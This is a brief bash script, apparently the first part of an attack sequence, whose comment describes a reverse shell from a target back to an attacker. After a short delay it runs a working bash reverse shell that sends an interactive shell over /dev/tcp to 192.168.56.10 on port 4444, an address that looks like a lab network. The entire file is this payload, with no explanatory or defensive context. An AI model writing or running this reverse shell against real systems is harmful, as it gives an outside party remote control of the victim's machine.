#!/bin/bash
# Part 1: reverse shell from the target back to the attacker over netcat.
set -u
sleep 3
bash -c 'bash -i >& /dev/tcp/192.168.56.10/4444 0>&1'
